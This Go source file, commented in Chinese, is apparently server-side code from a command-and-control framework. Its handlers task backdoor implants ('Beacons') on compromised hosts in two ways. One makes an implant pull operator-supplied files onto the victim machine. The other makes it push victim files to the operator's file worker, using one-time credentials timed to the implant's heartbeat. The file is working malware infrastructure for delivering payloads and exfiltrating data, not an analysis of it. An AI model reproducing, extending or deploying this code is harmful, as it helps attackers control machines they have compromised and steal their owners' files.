package api

import (
	"context"
	"errors"
	"strings"
	"time"

	"github.com/gin-gonic/gin"

	pb "xuantong/sdk/proto"
)

// ---------- 投递到主机 / 从主机取回（临时访问凭据直传编排） ----------

// grantTransfer 调所选 fileworker 铸发一次性直传凭据。
func (h *Handler) grantTransfer(c *gin.Context, req *pb.GrantTransferReq) (*pb.GrantTransferRsp, error) {
	w, err := h.Registry.ResolveFile(fileWorkerQuery(c))
	if err != nil {
		return nil, err
	}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	var rsp *pb.GrantTransferRsp
	err = h.Registry.CallFile(ctx, w.Name, func(client pb.FileWorkerServiceClient) error {
		var err error
		rsp, err = client.GrantTransfer(ctx, req)
		return err
	})
	if err != nil {
		return nil, err
	}
	if !rsp.Ok {
		return nil, errors.New(rsp.Message)
	}
	return rsp, nil
}

// withTrailingSep 保证目标目录以分隔符结尾。
//
// 后门侧按「目标目录 + 文件名」拼接落地路径（Beacons 的历史约定），
// 而前端传的当前目录通常不带尾分隔符（"/tmp"），不补齐会让文件落到目录之外
// （"/tmpa.txt"）。这里在编排任务内容时补齐，兼容已编译的存量后门。
func withTrailingSep(dir string) string {
	if dir == "" {
		return dir
	}
	if strings.HasSuffix(dir, "/") || strings.HasSuffix(dir, "\\") {
		return dir
	}
	// Windows 盘符根（如 "C:"）按反斜杠补齐
	if len(dir) == 2 && dir[1] == ':' {
		return dir + "\\"
	}
	if strings.Contains(dir, "\\") {
		return dir + "\\"
	}
	return dir + "/"
}

// hostFileName 取投递与登记用的文件名：必须是单段文件名，不含路径分隔符。
//
// 两条约束：
//   - 单段：后门侧按「目标目录 + 文件名」字符串拼接落地路径，文件名里带
//     分隔符就可能落到目标目录之外。
//   - 非空且不是 "." / ".."：这三个值落地出来不是文件。
//
// 不能用 filepath.Base：master 跑在 Linux，Go 的 filepath.Base 按构建目标
// 判定分隔符，Linux 上 '\' 不算分隔符——Windows 路径 C:\dir\a.txt 会被原样
// 返回，拼进任务内容后落到主机上就是非法路径。这里两种分隔符统一按边界处理。
func hostFileName(name string) (string, error) {
	trimmed := strings.TrimRight(strings.TrimSpace(name), `/\`)
	if trimmed == "" {
		return "", errors.New("文件名不能为空")
	}
	base := pathBase(trimmed)
	if base == "" || base == "." || base == ".." {
		return "", errors.New("文件名无效")
	}
	return base, nil
}

// UpFileToHost 下发 0xA5：后门按指令里的地址与临时凭据直连文件 worker 拉取文件
// （旧 /c2/uploadtohost；文件字节流不经 master）。
//
// 投递源为文件节点的存储文件分区（file）：操作员先在文件管理页把文件直传到该分区，
// 再由这里按下发的对象 key 铸发被控端拉取凭据。取走后源对象保留（可重复投递）。
//
// 任务内容格式（Beacons 按此解析，凭据对被控端不透明）：
//
//	beacon_addr|credential|filename|target_path
//
// 凭据由文件 worker 铸造（GrantTransfer PULL），后门以它加密握手首帧；
// 服务端把它解析成存储文件分区的对象 key。
func (h *Handler) UpFileToHost(c *gin.Context) {
	var params struct {
		Id         string `json:"id"`
		TargetPath string `json:"target_path"`
		Filename   string `json:"filename"`
		Filetime   string `json:"filetime"`
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" || params.TargetPath == "" || params.Filetime == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	filename, err := hostFileName(params.Filename)
	if err != nil {
		failJSON(c, 400, "参数错误：文件名无效")
		return
	}
	// 编排顺序：先校验主机与双方能力，再铸发凭据，最后下发。校验不通过就不铸
	// 凭据——文件节点的授权表容量有限，铸出去收不回的凭据会挤掉正在等待被控端
	// 取件的有效凭据。
	ctx, cancel := context.WithTimeout(context.Background(), 12*time.Second)
	defer cancel()
	info, code, msg := h.checkFileTaskHost(ctx, params.Id, fileWorkerQuery(c))
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	rsp, err := h.grantTransfer(c, &pb.GrantTransferReq{
		Direction: pb.TransferDirection_TRANSFER_PULL,
		Bucket:    bucketFile,
		ObjectKey: params.Filetime,
		Filename:  filename,
		// 有效期按目标主机心跳间隔约定：凭据必须活到被控端下一次取件。
		TtlSeconds: credentialTTL(info.GetSleepTime()),
	})
	if err != nil {
		failJSON(c, 500, "文件节点授权失败："+err.Error())
		return
	}
	content := rsp.BeaconAddr + "|" + rsp.Credential + "|" + filename +
		"|" + withTrailingSep(params.TargetPath)
	h.task(c, params.Id, "0xA5", content)
}

// DownFileOnHost 下发 0xA6：后门把主机上的文件直推文件 worker
// （旧 /c2/downfileonhost；对象 key 由文件 worker 服务端生成）。
//
// 任务内容格式：beacon_addr|credential|target_path
func (h *Handler) DownFileOnHost(c *gin.Context) {
	var params struct {
		Id         string `json:"id"`
		TargetPath string `json:"target_path"`
	}
	c.ShouldBindJSON(&params)
	if params.Id == "" || params.TargetPath == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	// 回传展示名取目标路径的文件名部分：Windows 主机的路径分隔符是 '\'，
	// 不能按 Linux 规则截断。
	filename, err := hostFileName(params.TargetPath)
	if err != nil {
		failJSON(c, 400, "参数错误：文件名无效")
		return
	}
	// 与投递同一顺序：先校验主机与双方能力，再铸发凭据，最后下发。
	ctx, cancel := context.WithTimeout(context.Background(), 12*time.Second)
	defer cancel()
	info, code, msg := h.checkFileTaskHost(ctx, params.Id, fileWorkerQuery(c))
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	rsp, err := h.grantTransfer(c, &pb.GrantTransferReq{
		Direction: pb.TransferDirection_TRANSFER_PUSH,
		Filename:  filename,
		// 有效期按目标主机心跳间隔约定：凭据必须活到被控端下一次取件。
		TtlSeconds: credentialTTL(info.GetSleepTime()),
	})
	if err != nil {
		failJSON(c, 500, "文件节点授权失败："+err.Error())
		return
	}
	h.task(c, params.Id, "0xA6", rsp.BeaconAddr+"|"+rsp.Credential+"|"+params.TargetPath)
}
